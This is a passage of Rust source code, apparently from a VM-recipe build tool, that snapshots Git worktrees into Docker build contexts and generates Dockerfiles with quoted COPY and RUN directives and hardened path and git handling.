    // clean/process filters can execute during those operations. The shared
    // snapshot boundary captures raw tracked bytes descriptor-relatively and
    // gives us a fresh repository whose metadata is safe to query and copy.
    let snapshot =
        build_isolated_git_snapshot(&worktree.root).map_err(|error| DockerBuildError::Io {
            message: format!(
                "capture isolated tracked Docker context from {}: {error:#}",
                worktree.root.join(&worktree.recipe_prefix).display()
            ),
        })?;
    let frozen_root = snapshot.workspace_path();
    let frozen_recipe_root = frozen_root.join(&worktree.recipe_prefix);
    if !frozen_recipe_root.is_dir() {
        return Err(DockerBuildError::Io {
            message: format!(
                "nested recipe root {} is absent from the tracked Git snapshot",
                worktree.recipe_prefix.display()
            ),
        });
    }

    let root_recipe = worktree.recipe_prefix.as_os_str().is_empty();
    if root_recipe {
        let git_path = frozen_root.join(".git");
        if git_path.exists() {
            copy_git_metadata(&git_path, &context_dir.join(".git")).map_err(|e| {
                DockerBuildError::Io {
                    message: format!("copy git metadata {}: {e}", git_path.display()),
                }
            })?;
        }
    }

    for source_rel in git_tracked_context_paths(frozen_root)? {
        let context_rel = if root_recipe {
            source_rel.clone()
        } else {
            let Ok(relative_to_recipe) = source_rel.strip_prefix(&worktree.recipe_prefix) else {
                continue;
            };
            let Some(relative_to_recipe) = normalize_context_relative_path(relative_to_recipe)
            else {
                continue;
            };
            relative_to_recipe
        };
        copy_context_path_if_present_as(frozen_root, &source_rel, context_dir, &context_rel)?;
    }
    for rel in recipe_declared_context_inputs(recipe) {
        copy_context_path_if_present(
            &worktree.root.join(&worktree.recipe_prefix),
            &rel,
            context_dir,
        )?;
    }
    if root_recipe {
        copy_submodule_worktree_git_metadata(frozen_root, context_dir)?;
        write_precomputed_dirty_patches(&snapshot, context_dir)?;
    }
    Ok(())
}

fn git_tracked_context_paths(recipe_root: &Path) -> Result<Vec<PathBuf>, DockerBuildError> {
    let output = hardened_git_command()
        .arg("-C")
        .arg(recipe_root)
        .args(["ls-files", "--recurse-submodules", "-z"])
        .reliable_output()
        .map_err(|e| DockerBuildError::Io {
            message: format!("run git ls-files in {}: {e}", recipe_root.display()),
        })?;
    if !output.status.success() {
        return Err(DockerBuildError::Io {
            message: format!(
                "git ls-files --recurse-submodules failed in {}; stderr: {}",
                recipe_root.display(),
                String::from_utf8_lossy(&output.stderr).trim()
            ),
        });
    }

    parse_git_tracked_context_paths(&output.stdout, recipe_root)
}

fn parse_git_tracked_context_paths(
    stdout: &[u8],
    recipe_root: &Path,
) -> Result<Vec<PathBuf>, DockerBuildError> {
    if (!stdout.is_empty() && stdout.last() != Some(&0))
        || stdout.first() == Some(&0)
        || stdout.windows(2).any(|pair| pair == [0, 0])
    {
        return Err(DockerBuildError::Io {
            message: format!(
                "git ls-files returned a malformed path stream in {}",
                recipe_root.display()
            ),
        });
    }

    let mut paths = Vec::new();
    for raw in stdout.split(|byte| *byte == 0) {
        if raw.is_empty() {
            continue;
        }
        let path = git_path_from_bytes(raw, recipe_root)?;
        let path = normalize_context_relative_path(&path).ok_or_else(|| DockerBuildError::Io {
            message: format!(
                "git ls-files returned an unsafe tracked path in {}",
                recipe_root.display()
            ),
        })?;
        if !is_precomputed_dirty_patch_path(&path) {
            paths.push(path);
        }
    }
    Ok(paths)
}

#[cfg(unix)]
fn git_path_from_bytes(raw: &[u8], _recipe_root: &Path) -> Result<PathBuf, DockerBuildError> {
    use std::os::unix::ffi::OsStringExt as _;

    Ok(PathBuf::from(std::ffi::OsString::from_vec(raw.to_vec())))
}

#[cfg(not(unix))]
fn git_path_from_bytes(raw: &[u8], recipe_root: &Path) -> Result<PathBuf, DockerBuildError> {
    let path = std::str::from_utf8(raw).map_err(|_| DockerBuildError::Io {
        message: format!(
            "git ls-files returned a non-UTF-8 tracked path in {}",
            recipe_root.display()
        ),
    })?;
    Ok(PathBuf::from(path))
}

fn write_precomputed_dirty_patches(
    snapshot: &IsolatedGitSnapshot,
    context_dir: &Path,
) -> Result<(), DockerBuildError> {
    for repository in snapshot.repositories() {
        let source = snapshot.workspace_path().join(&repository.relative_path);
        let dest = context_dir.join(&repository.relative_path);
        write_precomputed_dirty_patch_for_repo(&source, &dest)?;
    }
    Ok(())
}

fn write_precomputed_dirty_patch_for_repo(
    source_root: &Path,
    context_root: &Path,
) -> Result<(), DockerBuildError> {
    // `source_root` must be a generated ah-source-snapshot repository. Git
    // worktree conversion is forbidden on host checkouts because local
    // clean/process filter configuration can execute arbitrary commands.
    let output = hardened_git_command()
        .arg("-C")
        .arg(source_root)
        .args(["diff", "--binary", "--ignore-submodules=all", "HEAD", "--"])
        .reliable_output()
        .map_err(|e| DockerBuildError::Io {
            message: format!("run git diff in {}: {e}", source_root.display()),
        })?;
    if !output.status.success() {
        return Err(DockerBuildError::Io {
            message: format!(
                "git diff --binary failed in {}; stderr: {}",
                source_root.display(),
                String::from_utf8_lossy(&output.stderr).trim()
            ),
        });
    }
    if output.stdout.is_empty() {
        return Ok(());
    }
    std::fs::create_dir_all(context_root).map_err(|e| DockerBuildError::Io {
        message: format!("create context patch dir {}: {e}", context_root.display()),
    })?;
    let patch_path = context_root.join(PRECOMPUTED_DIRTY_PATCH);
    std::fs::write(&patch_path, output.stdout).map_err(|e| DockerBuildError::Io {
        message: format!(
            "write precomputed dirty patch {}: {e}",
            patch_path.display()
        ),
    })
}

fn recipe_declared_context_inputs(recipe: &Recipe) -> Vec<PathBuf> {
    recipe
        .execution_stages()
        .into_iter()
        .flat_map(|stage| {
            stage
                .idempotence_script_paths()
                .into_iter()
                .chain(stage.cache_key_inputs.iter().map(std::string::String::as_str))
        })
        .filter_map(|raw| normalize_context_relative_path(Path::new(raw)))
        .collect()
}

fn normalize_context_relative_path(path: &Path) -> Option<PathBuf> {
    if path.as_os_str().is_empty() || path.is_absolute() {
        return None;
    }
    let mut out = PathBuf::new();
    for component in path.components() {
        match component {
            Component::Normal(part) => out.push(part),
            Component::CurDir => {}
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => return None,
        }
    }
    if out.as_os_str().is_empty() {
        None
    } else {
        Some(out)
    }
}

fn is_precomputed_dirty_patch_path(path: &Path) -> bool {
    path.file_name()
        .and_then(|name| name.to_str())
        .is_some_and(|name| name == PRECOMPUTED_DIRTY_PATCH)
}

fn copy_context_path_if_present(
    recipe_root: &Path,
    rel: &Path,
    context_dir: &Path,
) -> Result<(), DockerBuildError> {
    copy_context_path_if_present_as(recipe_root, rel, context_dir, rel)
}

fn copy_context_path_if_present_as(
    source_root: &Path,
    source_rel: &Path,
    context_dir: &Path,
    context_rel: &Path,
) -> Result<(), DockerBuildError> {
    let Some(source_rel) = normalize_context_relative_path(source_rel) else {
        return Ok(());
    };
    let Some(context_rel) = normalize_context_relative_path(context_rel) else {
        return Ok(());
    };
    if is_precomputed_dirty_patch_path(&source_rel) || is_precomputed_dirty_patch_path(&context_rel)
    {
        return Ok(());
    }
    let src = source_root.join(&source_rel);
    if !src.exists() {
        return Ok(());
    }
    let dest = context_dir.join(&context_rel);
    if dest.exists() {
        return Ok(());
    }
    copy_context_entry(&src, &dest).map_err(|e| DockerBuildError::Io {
        message: format!("copy tracked context path {}: {e}", src.display()),
    })
}

fn copy_context_entry(src: &Path, dst: &Path) -> std::io::Result<()> {
    let meta = std::fs::symlink_metadata(src)?;
    if meta.file_type().is_symlink() {
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        #[cfg(unix)]
        {
            let target = std::fs::read_link(src)?;
            std::os::unix::fs::symlink(target, dst)?;
        }
        #[cfg(not(unix))]
        std::fs::copy(src, dst).map(|_| ())?;
        return Ok(());
    }
    if meta.is_dir() {
        return copy_dir_recursive(src, dst);
    }
    if meta.is_file() {
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::copy(src, dst)?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = meta.permissions().mode();
            let mut new_perm = std::fs::metadata(dst)?.permissions();
            new_perm.set_mode(mode);
            std::fs::set_permissions(dst, new_perm)?;
        }
    }
    Ok(())
}

fn copy_submodule_worktree_git_metadata(
    recipe_root: &Path,
    context_dir: &Path,
) -> Result<(), DockerBuildError> {
    let gitmodules = recipe_root.join(".gitmodules");
    if !gitmodules.is_file() {
        return Ok(());
    }
    let content = std::fs::read_to_string(&gitmodules).map_err(|e| DockerBuildError::Io {
        message: format!("read {gitmodules:?}: {e}"),
    })?;
    for submodule_path in parse_gitmodules_paths(&content) {
        let Some(rel) = normalize_context_relative_path(&submodule_path) else {
            continue;
        };
        let src = recipe_root.join(&rel).join(".git");
        if !src.exists() {
            continue;
        }
        let dest = context_dir.join(&rel).join(".git");
        if dest.exists() {
            continue;
        }
        copy_context_entry(&src, &dest).map_err(|e| DockerBuildError::Io {
            message: format!("copy submodule git metadata {}: {e}", src.display()),
        })?;
    }
    Ok(())
}

// Fallback for non-git recipe roots used by tests and simple hand-authored
// recipes. Real project roots should take the Git-index export path above so
// nested build artifacts do not enter the Docker context.
fn materialize_fallback_recipe_root_context(
    recipe_root: &Path,
    context_dir: &Path,
) -> Result<(), DockerBuildError> {
    std::fs::create_dir_all(context_dir).map_err(|e| DockerBuildError::Io {
        message: format!("create fallback context {context_dir:?}: {e}"),
    })?;

    const SKIP_TOP_LEVEL: &[&str] = &[
        "vm-recipe.toml",
        "devcontainer-recipe.toml",
        "Dockerfile",
        "result",
        "target",
        "node_modules",
        "build",
        ".build",
        "dist",
        ".dist",
        "out",
        "_build",
        ".cargo",
        ".gradle",
        ".m2",
        ".yarn",
        ".pnpm-store",
        ".vscode",
        ".idea",
    ];

    for entry in std::fs::read_dir(recipe_root).map_err(|e| DockerBuildError::Io {
        message: format!("read recipe root: {e}"),
    })? {
        let entry = entry.map_err(|e| DockerBuildError::Io {
            message: format!("read recipe root entry: {e}"),
        })?;
        let name = entry.file_name();
        let name_str = name.to_string_lossy();
        if name_str == ".git" {
            // Git did not take this root for a repository, so a `.git` that
            // leads outside the checkout is not one either: refuse it.
            refuse_git_metadata_outside(recipe_root, &entry.path())?;
            copy_git_metadata(&entry.path(), &context_dir.join(".git")).map_err(|e| {
                DockerBuildError::Io {
                    message: format!("copy git metadata {:?}: {e}", entry.path()),
                }
            })?;
            continue;
        }
        if should_skip_fallback_top_level_entry(&name_str, &entry) {
            continue;
        }
        if name_str == "result" || name_str.starts_with("result-") {
            continue;
        }
        if SKIP_TOP_LEVEL.iter().any(|s| *s == name_str.as_ref()) {
            continue;
        }
        let src = entry.path();
        let dest = context_dir.join(&name);
        if dest.exists() {
            continue;
        }
        let ty = entry.file_type().map_err(|e| DockerBuildError::Io {
            message: format!("stat {src:?}: {e}"),
        })?;
        if ty.is_dir() {
            copy_dir_recursive(&src, &dest).map_err(|e| DockerBuildError::Io {
                message: format!("copy {src:?}: {e}"),
            })?;
        } else if ty.is_file() {
            std::fs::copy(&src, &dest).map_err(|e| DockerBuildError::Io {
                message: format!("copy {src:?}: {e}"),
            })?;
        }
    }
    Ok(())
}

fn should_skip_fallback_top_level_entry(name: &str, entry: &std::fs::DirEntry) -> bool {
    if !name.starts_with('.') {
        return false;
    }

    // Preserve declarative Git submodule metadata when fallback materialisation
    // runs outside a Git worktree, but keep local dotfiles such as `.env`,
    // `.npmrc`, `.pypirc`, and editor/runtime state out of VM image contexts.
    if name == ".gitmodules" {
        return false;
    }

    entry
        .file_type()
        .map(|ty| ty.is_dir() || ty.is_file() || ty.is_symlink())
        .unwrap_or(true)
}

#[derive(Clone, Debug)]
struct DockerStageHostFile {
    context_path: String,
    dest: String,
    mode: String,
}

type DockerStageHostFiles = BTreeMap<(String, usize), DockerStageHostFile>;

fn materialize_stage_host_files(
    recipe: &Recipe,
    recipe_root: &Path,
    context_dir: &Path,
    scope: DockerBuildScope,
) -> Result<DockerStageHostFiles, DockerBuildError> {
    let mut files = DockerStageHostFiles::new();
    for stage in docker_execution_stages(recipe, scope) {
        for (index, host_file) in stage.host_files.iter().enumerate() {
            let Some(source_path) =
                resolve_host_file_source(&host_file.source, recipe_root, host_file.optional)
                    .map_err(|error| DockerBuildError::Io {
                        message: format!(
                            "stage '{}': resolve host_file source '{}': {error}",
                            stage.name, host_file.source
                        ),
                    })?
            else {
                continue;
            };

            let file_name =
                source_path.file_name().and_then(|name| name.to_str()).unwrap_or("blob");
            let context_rel = PathBuf::from("_ah_host_files")
                .join(sanitize_context_component(&stage.name))
                .join(index.to_string())
                .join(sanitize_context_component(file_name));
            let context_abs = context_dir.join(&context_rel);
            if let Some(parent) = context_abs.parent() {
                std::fs::create_dir_all(parent).map_err(|e| DockerBuildError::Io {
                    message: format!("mkdir {parent:?}: {e}"),
                })?;
            }
            crate::outside::copy_beneath(recipe_root, &source_path, &context_abs).map_err(|e| {
                DockerBuildError::Io {
                    message: format!("copy host_file {source_path:?} -> {context_abs:?}: {e}"),
                }
            })?;
            if host_file.strip {
                strip_host_file(&context_abs, &source_path)?;
            }
            files.insert(
                (stage.name.clone(), index),
                DockerStageHostFile {
                    context_path: docker_context_path(&context_rel),
                    dest: host_file.dest.clone(),
                    mode: host_file.mode.clone(),
                },
            );
        }
    }
    Ok(files)
}

fn strip_host_file(context_path: &Path, source_path: &Path) -> Result<(), DockerBuildError> {
    let output = Command::new("strip")
        .arg("--strip-all")
        .arg(context_path)
        .reliable_output()
        .map_err(|e| DockerBuildError::Io {
            message: format!(
                "strip host_file copy {} from {}: {e}",
                context_path.display(),
                source_path.display()
            ),
        })?;
    if output.status.success() {
        return Ok(());
    }
    Err(DockerBuildError::Io {
        message: format!(
            "strip host_file copy {} from {} failed with status {}; stderr: {}",
            context_path.display(),
            source_path.display(),
            output.status,
            String::from_utf8_lossy(&output.stderr).trim()
        ),
    })
}

fn sanitize_context_component(value: &str) -> String {
    let sanitized = value
        .chars()
        .map(|ch| {
            if ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-') {
                ch
            } else {
                '_'
            }
        })
        .collect::<String>();
    if sanitized.is_empty() {
        "blob".to_string()
    } else {
        sanitized
    }
}

fn docker_context_path(path: &Path) -> String {
    path.to_string_lossy().replace('\\', "/")
}

/// Generate a Dockerfile that wraps the recipe's `[[stage]]` blocks
/// as `COPY` + `RUN` directives appended to a minimal `FROM <base>`
/// header. Used when the recipe does NOT ship a sibling Dockerfile.
#[cfg(test)]
fn render_dockerfile_from_scratch(recipe: &Recipe) -> String {
    render_dockerfile_from_scratch_and_host_files(
        recipe,
        &DockerStageHostFiles::new(),
        DockerBuildScope::FullGraph,
    )
}

fn render_dockerfile_from_scratch_and_host_files(
    recipe: &Recipe,
    host_files: &DockerStageHostFiles,
    scope: DockerBuildScope,
) -> String {
    if recipe.layer3_source.is_some() {
        return render_dependency_first_dockerfile(recipe, host_files, scope);
    }

    let mut s = String::new();
    s.push_str(&format!(
        "# Generated by ah-vm-recipe::docker — DO NOT EDIT\n# recipe: {}\nFROM {}\n",
        recipe.recipe.name, recipe.base.image,
    ));
    s.push_str("WORKDIR /tmp/ah-vm-build\n");
    for stage in docker_execution_stages(recipe, scope) {
        append_stage_shares(&mut s, stage);
        append_stage_action_copies(&mut s, stage, "stage");
        append_stage_host_files(&mut s, stage, host_files);
        if let Some(user) = &stage.user {
            s.push_str(&format!("USER {user}\n"));
        }
        append_stage_run(&mut s, stage);
    }
    append_output_env(&mut s, recipe);
    append_final_workdir(&mut s, recipe, scope);
    s
}

fn render_dependency_first_dockerfile(
    recipe: &Recipe,
    host_files: &DockerStageHostFiles,
    scope: DockerBuildScope,
) -> String {
    let source = recipe.layer3_source.as_ref().expect("caller checked [layer3_source]");
    let warmup_index = recipe
        .layer3_source_warmup_index()
        .expect("validated dependency-first warmup stage");
    let warmup_stage = &recipe.layer3_stages()[warmup_index];
    let source_user = warmup_stage.user.as_deref().unwrap_or("root");

    let mut s = String::new();
    s.push_str("# syntax=docker/dockerfile:1.7\n");
    s.push_str(&format!(
        "# Generated by ah-vm-recipe::docker - DO NOT EDIT\n# recipe: {}\nFROM {} AS ah-layer3-dependency-warmup\n",
        recipe.recipe.name, recipe.base.image,
    ));
    s.push_str("WORKDIR /tmp/ah-vm-build\n");
    append_dependency_context(&mut s, source, source_user);

    for (index, stage) in recipe.layer3_stages().iter().enumerate() {
        append_stage_shares_except(&mut s, stage, Some(&source.share));
        append_stage_action_copies(&mut s, stage, "layer3-stage");
        append_stage_host_files(&mut s, stage, host_files);
        if let Some(user) = &stage.user {
            s.push_str(&format!("USER {user}\n"));
        }
        append_stage_run(&mut s, stage);

        if index == warmup_index && dependency_first_build_includes_checkout(recipe, scope) {
            append_checkout_seed_boundary(&mut s, source, source_user);
        }
    }

    if scope == DockerBuildScope::FullGraph {
        for stage in recipe.layer4_stages() {
            append_stage_shares_except(&mut s, stage, Some(&source.share));
            append_stage_action_copies(&mut s, stage, "layer4-stage");
            append_stage_host_files(&mut s, stage, host_files);
            if let Some(user) = &stage.user {
                s.push_str(&format!("USER {user}\n"));
            }
            append_stage_run(&mut s, stage);
        }
    }

    append_output_env(&mut s, recipe);
    append_final_workdir(&mut s, recipe, scope);
    s
}

fn dependency_first_build_includes_checkout(recipe: &Recipe, scope: DockerBuildScope) -> bool {
    !recipe.has_dependency_only_layer3() || scope == DockerBuildScope::FullGraph
}

fn append_dependency_context(
    dockerfile: &mut String,
    source: &crate::schema::Layer3Source,
    source_user: &str,
) {
    let mount_path = format!("/mnt/{}", source.share);
    dockerfile.push_str("USER root\n");
    dockerfile.push_str(&format!(
        "RUN mkdir -p {} /mnt && chown {} {} && rm -rf {} && ln -s {} {}\n",
        shell_quote(&source.destination),
        shell_quote(source_user),
        shell_quote(&source.destination),
        shell_quote(&mount_path),
        shell_quote(&source.destination),
        shell_quote(&mount_path),
    ));
    dockerfile.push_str(&format!(
        "COPY --chown={source_user} {}\n",
        dockerfile_json_array(&[
            &format!(
                "{}/",
                docker_context_path(&dependency_context_rel(&source.share))
            ),
            &format!("{}/", source.destination.trim_end_matches('/')),
        ])
    ));
}

fn append_checkout_seed_boundary(
    dockerfile: &mut String,
    source: &crate::schema::Layer3Source,
    source_user: &str,
) {
    dockerfile.push_str("FROM scratch AS ah-layer3-checkout-carrier\n");
    dockerfile.push_str(&format!(
        "COPY {}\n",
        dockerfile_json_array(&[
            &format!(
                "{}/",
                docker_context_path(&checkout_seed_context_rel(&source.share))
            ),
            "/seed/",
        ])
    ));
    dockerfile.push_str("FROM ah-layer3-dependency-warmup AS ah-layer3-checkout-materialized\n");
    dockerfile.push_str(&format!("USER {source_user}\n"));
    dockerfile.push_str(&format!(
        "RUN --mount=type=bind,from=ah-layer3-checkout-carrier,source=/seed,target=/tmp/ah-layer3-seed,readonly /tmp/ah-layer3-seed/materialize.sh /tmp/ah-layer3-seed {}\n",
        shell_quote(&source.destination),
    ));
}

/// Append the recipe's `[[stage]]` blocks as a probe-suffix on top
/// of a sibling Dockerfile body.
#[cfg(test)]
fn render_dockerfile_with_sibling(body: &str, recipe: &Recipe) -> String {
    render_dockerfile_with_sibling_and_host_files(
        body,
        recipe,
        &DockerStageHostFiles::new(),
        DockerBuildScope::FullGraph,
    )
}

fn render_dockerfile_with_sibling_and_host_files(
    body: &str,
    recipe: &Recipe,
    host_files: &DockerStageHostFiles,
    scope: DockerBuildScope,
) -> String {
    let mut s = body.trim_end().to_string();
    s.push('\n');
    s.push_str(&format!(
        "\n# Appended by ah-vm-recipe::docker — recipe: {}\n",
        recipe.recipe.name,
    ));
    for stage in docker_execution_stages(recipe, scope) {
        append_stage_shares(&mut s, stage);
        append_stage_action_copies(&mut s, stage, "probe-stage");
        append_stage_host_files(&mut s, stage, host_files);
        if let Some(user) = &stage.user {
            s.push_str(&format!("USER {user}\n"));
        }
        append_stage_run(&mut s, stage);
    }
    append_output_env(&mut s, recipe);
    append_final_workdir(&mut s, recipe, scope);
    s
}

fn append_output_env(s: &mut String, recipe: &Recipe) {
    for (key, value) in &recipe.output.env.0 {
        s.push_str(&format!("ENV {key}={}\n", dockerfile_quote(value)));
    }
}

fn append_final_workdir(s: &mut String, recipe: &Recipe, scope: DockerBuildScope) {
    let stages = docker_execution_stages(recipe, scope);
    if let Some(workdir) = stages
        .iter()
        .rev()
        .find_map(|stage| stage.env.0.get("AH_PROJECT_BUILD_ROOT"))
        .or_else(|| stages.iter().rev().find_map(|stage| stage.env.0.get("AH_PROJECT_ROOT")))
    {
        s.push_str(&format!("WORKDIR {workdir}\n"));
        return;
    }

    if let Some(tag) = stages
        .iter()
        .flat_map(|stage| stage.shares.iter())
        .map(|share| share.tag.as_str())
        .next()
    {
        s.push_str(&format!("WORKDIR /mnt/{tag}\n"));
    }
}

fn append_stage_run(s: &mut String, stage: &crate::schema::Stage) {
    s.push_str("RUN ");
    let env_prefix = stage_env_shell_prefix(stage);
    if !env_prefix.is_empty() {
        s.push_str(&env_prefix);
        s.push(' ');
    }
    if stage.has_explicit_idempotence() {
        s.push_str(&format!(
            "sh -eu -c {}\n",
            shell_quote(&stage_idempotence_shell(stage))
        ));
    } else {
        s.push_str(&format!(
            "/tmp/ah-vm-build/{name}-script.sh\n",
            name = stage.name,
        ));
    }
}

fn append_stage_action_copies(s: &mut String, stage: &crate::schema::Stage, label: &str) {
    if stage.has_explicit_idempotence() {
        let action_dir = stage_action_dir(stage);
        let context_dir = docker_context_path(&stage_action_context_dir(stage));
        let context_source = format!("{context_dir}/");
        let action_destination = format!("{action_dir}/");
        s.push_str(&format!(
            "# {label}: {} (check/repair/verify)\n",
            stage.name
        ));
        s.push_str(&format!(
            "COPY {}\n",
            dockerfile_json_array(&[context_source.as_str(), action_destination.as_str()])
        ));
        s.push_str("USER root\n");
        s.push_str(&format!(
            "RUN chmod +x {action_dir}/check.sh {action_dir}/repair.sh {action_dir}/verify.sh\n",
        ));
    } else {
        s.push_str(&format!(
            "# {label}: {}\nCOPY {} /tmp/ah-vm-build/{}-script.sh\n",
            stage.name, stage.script, stage.name,
        ));
        s.push_str("USER root\n");
        s.push_str(&format!(
            "RUN chmod +x /tmp/ah-vm-build/{name}-script.sh\n",
            name = stage.name,
        ));
    }
}

fn stage_action_scripts(stage: &crate::schema::Stage) -> Vec<(&'static str, &str)> {
    let mut scripts = Vec::new();
    if let Some(script) = stage.check_script() {
        scripts.push(("check", script));
    }
    scripts.push(("repair", stage.repair_script()));
    if let Some(script) = stage.verify_script() {
        scripts.push(("verify", script));
    }
    scripts
}

fn stage_idempotence_shell(stage: &crate::schema::Stage) -> String {
    let action_dir = stage_action_dir(stage);
    let check = format!("{action_dir}/check.sh");
    let repair = format!("{action_dir}/repair.sh");
    let verify = format!("{action_dir}/verify.sh");
    format!("if ! {check}; then {repair}; fi; {verify}")
}

fn stage_action_dir(stage: &crate::schema::Stage) -> String {
    format!("/tmp/ah-vm-build/stages/{}", stage.name)
}

fn stage_action_context_dir(stage: &crate::schema::Stage) -> PathBuf {
    PathBuf::from("_ah_stage_actions").join(sanitize_context_component(&stage.name))
}

fn append_stage_host_files(
    s: &mut String,
    stage: &crate::schema::Stage,
    host_files: &DockerStageHostFiles,
) {
    for (index, _) in stage.host_files.iter().enumerate() {
        let Some(file) = host_files.get(&(stage.name.clone(), index)) else {
            continue;
        };
        let dest_parent = Path::new(&file.dest)
            .parent()
            .filter(|parent| !parent.as_os_str().is_empty())
            .unwrap_or_else(|| Path::new("/"));
        s.push_str(&format!(
            "RUN mkdir -p {}\n",
            shell_quote(&dest_parent.display().to_string()),
        ));
        // Docker COPY defaults to root ownership regardless of USER. A private
        // carrier must belong to the named user that executes the stage so its
        // 0600 contract matches VM transfers.
        let chown = (file.mode == "0600")
            .then_some(stage.user.as_deref())
            .flatten()
            .filter(|user| *user != "root")
            .map(|owner| format!("--chown={owner} "))
            .unwrap_or_default();
        s.push_str(&format!(
            "COPY {chown}{}\n",
            dockerfile_json_array(&[file.context_path.as_str(), file.dest.as_str()])
        ));
        s.push_str(&format!(
            "RUN chmod {} {}\n",
            shell_quote(&file.mode),
            shell_quote(&file.dest),
        ));
    }
}

fn dockerfile_json_array(values: &[&str]) -> String {
    serde_json::to_string(values).unwrap_or_else(|_| "[]".to_string())
}

fn stage_env_shell_prefix(stage: &crate::schema::Stage) -> String {
    let mut values = stage
        .env
        .0
        .iter()
        .map(|(key, value)| format!("{key}={}", shell_quote(value)))
        .collect::<Vec<_>>();
    values.push(format!(
        "{STAGE_DEFINITION_IDENTITY_ENV}={}",
        shell_quote(&stage_definition_identity(stage))
    ));
    values.join(" ")
}

fn docker_execution_stages(recipe: &Recipe, scope: DockerBuildScope) -> Vec<&crate::schema::Stage> {
    match scope {
        DockerBuildScope::Layer3 => recipe.layer3_stages().iter().collect(),
        DockerBuildScope::FullGraph => recipe.execution_stages(),
    }
}

fn shell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', "'\"'\"'"))
}

fn append_stage_shares(s: &mut String, stage: &crate::schema::Stage) {
    append_stage_shares_except(s, stage, None);
}

fn append_stage_shares_except(
    s: &mut String,
    stage: &crate::schema::Stage,
    excluded_tag: Option<&str>,
) {
    if stage.shares.is_empty() {
        return;
    }

    let shares = stage
        .shares
        .iter()
        .filter(|share| excluded_tag != Some(share.tag.as_str()))
        .collect::<Vec<_>>();
    if shares.is_empty() {
        return;
    }

    s.push_str("USER root\nRUN mkdir -p /mnt\n");
    for share in shares {
        let chown = stage
            .user
            .as_deref()
            .filter(|user| *user != "root")
            .map(|user| format!("--chown={user}:{user} "))
            .unwrap_or_default();
        let context_path = docker_context_path(&share_context_rel(&share.tag));
        if let Some((copy_dest, symlink_dest)) = embedded_share_destination(stage, share) {
            s.push_str(&format!("COPY {chown}{context_path} {copy_dest}\n"));
            if symlink_dest != copy_dest {
                let symlink_parent = Path::new(&symlink_dest)
                    .parent()
                    .map(|path| path.display().to_string())
                    .unwrap_or_else(|| "/".to_string());
                s.push_str(&format!(
                    "RUN mkdir -p {} && ln -s {} {}\n",
                    shell_quote(&symlink_parent),
                    shell_quote(&copy_dest),
                    shell_quote(&symlink_dest)
                ));
            }
        } else {
            s.push_str(&format!("COPY {chown}{context_path} /mnt/{}\n", share.tag));
        }
    }
}

fn share_context_rel(tag: &str) -> PathBuf {
    PathBuf::from("_ah_shares").join(sanitize_context_component(tag))
}

fn dependency_context_rel(tag: &str) -> PathBuf {
    PathBuf::from("_ah_dependencies").join(sanitize_context_component(tag))
}

fn checkout_seed_context_rel(tag: &str) -> PathBuf {
    PathBuf::from("_ah_checkout_seed").join(sanitize_context_component(tag))
}

fn embedded_share_destination(
    stage: &crate::schema::Stage,
    share: &crate::schema::StageShare,
) -> Option<(String, String)> {
    if stage.env.0.get("AH_PROJECT_SOURCE_IS_EMBEDDED_CONTEXT").map(String::as_str) != Some("1") {
        return None;
    }
    let source_root = stage.env.0.get("AH_PROJECT_SOURCE_ROOT")?;
    let build_root = stage.env.0.get("AH_PROJECT_BUILD_ROOT")?;
    let expected_source_root = format!("/mnt/{}", share.tag);
    if source_root != &expected_source_root {
        return None;
    }
    Some((build_root.clone(), source_root.clone()))
}

pub(crate) fn sibling_dockerfile_for_recipe(
    recipe: &Recipe,
    recipe_root: &Path,
) -> Option<PathBuf> {
    if let Some(flavor) = recipe.base.flavor {
        let flavored = recipe_root.join(flavor_dockerfile_name(flavor));
        if flavored.is_file() {
            return Some(flavored);
        }
    }

    let plain = recipe_root.join("Dockerfile");
    if plain.is_file() {
        return Some(plain);
    }

    // The SC28 agents-base recipe declares the NixOS chain as the
    // default when no flavor is specified. Keep that compatibility
    // narrow: only use the implicit variant when no explicit flavor
    // was given and no plain Dockerfile exists.
    if recipe.base.flavor.is_none() {
        let default_nixos = recipe_root.join("Dockerfile.nixos");
        if default_nixos.is_file() {
            return Some(default_nixos);
        }
    }

    None
}

fn flavor_dockerfile_name(flavor: BaseFlavor) -> &'static str {
    match flavor {
        BaseFlavor::Nixos => "Dockerfile.nixos",
        BaseFlavor::Ubuntu => "Dockerfile.ubuntu",
        BaseFlavor::Hybrid => "Dockerfile.legacy-hybrid",
    }
}

fn base_image_build_arg(recipe: &Recipe) -> Option<(&'static str, String)> {
    let key = match recipe.base.flavor? {
        BaseFlavor::Nixos => "NIXOS_BASE_IMAGE",
        BaseFlavor::Ubuntu => "UBUNTU_BASE_IMAGE",
        BaseFlavor::Hybrid => "NIX_BASE_IMAGE",
    };
    Some((key, recipe.base.image.clone()))
}

fn validate_available_submodule_commits(recipe_root: &Path) -> Result<(), DockerBuildError> {
    let gitmodules = recipe_root.join(".gitmodules");
    if !gitmodules.is_file() || !recipe_root.join(".git").exists() {
        return Ok(());
    }

    let content = std::fs::read_to_string(&gitmodules).map_err(|e| DockerBuildError::Io {
        message: format!("read {gitmodules:?}: {e}"),
    })?;
    for submodule_path in parse_gitmodules_paths(&content) {
        let source_submodule = recipe_root.join(&submodule_path);
        let worktree_git = source_submodule.join(".git");
        if !worktree_git.is_dir() && !worktree_git.is_file() {
            continue;
        }
        let Some(expected_commit) = gitlink_commit_at_head(recipe_root, &submodule_path)? else {
            continue;
        };
        if git_commit_exists(&source_submodule, &expected_commit)? {
            continue;
        }
        return Err(DockerBuildError::SourceSubmoduleMissingCommit {
            path: submodule_path,
            commit: expected_commit,
            local_checkout: source_submodule,
        });
    }
    Ok(())
}

fn gitlink_commit_at_head(
    repo_root: &Path,
    submodule_path: &Path,
) -> Result<Option<String>, DockerBuildError> {
    let output = hardened_git_command()
        .arg("-C")
        .arg(repo_root)
        .args(["ls-tree", "HEAD", "--"])
        .arg(submodule_path)
        .reliable_output()
        .map_err(|e| DockerBuildError::Io {
            message: format!("run git ls-tree for {}: {e}", submodule_path.display()),
        })?;
    if !output.status.success() {
        return Ok(None);
    }
    let stdout = String::from_utf8_lossy(&output.stdout);
    let Some(line) = stdout.lines().next() else {
        return Ok(None);
    };
